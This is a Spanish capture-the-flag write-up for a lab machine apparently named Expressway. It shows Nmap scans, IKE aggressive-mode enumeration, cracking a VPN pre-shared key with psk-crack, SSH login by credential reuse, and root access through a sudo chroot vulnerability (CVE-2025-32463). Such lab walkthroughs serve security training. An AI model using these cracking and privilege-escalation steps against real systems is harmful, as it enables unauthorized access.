### 1. Escaneo de Nmap

Empezamos realizando un escaneo con Nmap para identificar los puertos TCP abiertos en la máquina objetivo.

```bash
nmap -p22 -Pn -sSVC -n --min-rate 5000 10.10.11.87 -vvv
```

Salida:

```bash
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 10.0p2 Debian 8 (protocol 2.0)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Como se puede observar, únicamente el puerto **22/tcp (SSH)** se encuentra abierto. Por lo tanto, es necesario obtener un usuario y sus credenciales para acceder al sistema.

### 2. Escaneo de puertos UDP

Dado que en el escaneo anterior solo se encontró un puerto TCP abierto, procedemos a escanear puertos UDP, ya que pueden existir servicios adicionales accesibles por este protocolo.

```bash
nmap -sU -sS -sV -vvv --top-ports 200 -T4 10.10.11.87
```

Salida:

```bash
PORT      STATE         SERVICE       REASON              VERSION
22/tcp    open          ssh           syn-ack ttl 63      OpenSSH 10.0p2 Debian 8 (protocol 2.0)
68/udp    open|filtered dhcpc         no-response
69/udp    open|filtered tftp          no-response
136/udp   open|filtered profile       no-response
500/udp   open          isakmp?       udp-response ttl 63
517/udp   open|filtered talk          no-response
631/udp   open|filtered ipp           no-response
3052/udp  open|filtered apc-3052      no-response
3456/udp  open|filtered IISrpc-or-vat no-response
4500/udp  open|filtered nat-t-ike     no-response
5001/udp  open|filtered commplex-link no-response
11487/udp open|filtered unknown       no-response
49185/udp open|filtered unknown       no-response
49191/udp open|filtered unknown       no-response
49192/udp open|filtered unknown       no-response
```

Aunque hay varios puertos filtrados, el que más llama la atención es el **puerto 500/udp**, que corresponde al servicio **ISAKMP**.

### 3. Enumeración de ISAKMP

ISAKMP se utiliza para el establecimiento de túneles VPN mediante IPsec.

Para enumerarlo utilizamos la herramienta **ike-scan** y verificamos si está configurado con **PSK** y **Aggressive Mode**.

```bash
ike-scan -M -A 10.10.11.87
```

Salida:

```bash
Starting ike-scan 1.9.5 with 1 hosts (http://www.nta-monitor.com/tools/ike-scan/)
10.10.11.87	Aggressive Mode Handshake returned
	HDR=(CKY-R=4667af23f57e7077)
	SA=(Enc=3DES Hash=SHA1 Group=2:modp1024 Auth=PSK LifeType=Seconds LifeDuration=28800)
	KeyExchange(128 bytes)
	Nonce(32 bytes)
	ID(Type=ID_USER_FQDN, Value=ike@expressway.htb)
	VID=09002689dfd6b712 (XAUTH)
	VID=afcad71368a1f1c96b8696fc77570100 (Dead Peer Detection v1.0)
	Hash(20 bytes)
```

La salida confirma lo siguiente:

- Aggressive Mode habilitado
- Autenticación mediante PSK
- Identidad del usuario: `ike@expressway.htb`
- Soporte para XAUTH

### 4. Explotación

Guardamos el handshake en un archivo compatible con **psk-crack**.

```bash
ike-scan -M -A --id=ike@expressway.htb --pskcrack=ike.psk 10.10.11.87
```

A continuación crackeamos la clave PSK usando **rockyou.txt**.

```bash
psk-crack -d /usr/share/wordlists/rockyou.txt ike.psk
```

Salida:

```bash
key "freakingrockstarontheroad" matches SHA1 hash e17576845bb0dd9d63074b6fb21f4c4de1cf84b9
```

Se obtiene correctamente la clave PSK.

### 5. Acceso por SSH

Probamos reutilización de credenciales y logramos acceder por SSH con el usuario **ike**.

```bash
ssh ike@10.10.11.87
```

Una vez dentro, se obtiene la flag de usuario.

### 6. Post-explotación

En el directorio home del usuario encontramos varias herramientas relacionadas con la escalada de privilegios.

```bash
ike@expressway:~$ ls
exploit.sh  linenum.sh  linpeas.sh  linpeas.sh.1  rev.elf  user.txt
```

Esto indica que el archivo **exploit.sh** es probablemente el método previsto para escalar privilegios.

### 7. Escalada de privilegios

Al revisar el contenido del script, se observa que explota la vulnerabilidad **CVE-2025-32463**, que afecta a versiones vulnerables de **sudo**.

El sistema utiliza la versión:

```
ike@expressway:~$ sudo --version | head -n 1
Sudo version 1.9.17
```

La vulnerabilidad permite abusar del parámetro `--chroot (-R)` de sudo para cargar librerías NSS controladas por el atacante y obtener una shell como root.

### 8. Acceso a root

Ejecutamos el exploit:

```bash
./exploit.sh
```

Resultado:

```bash
[*] Running exploit…
root@expressway:/#
```

Con esto se obtiene acceso como **root**, completando la máquina Expressway.
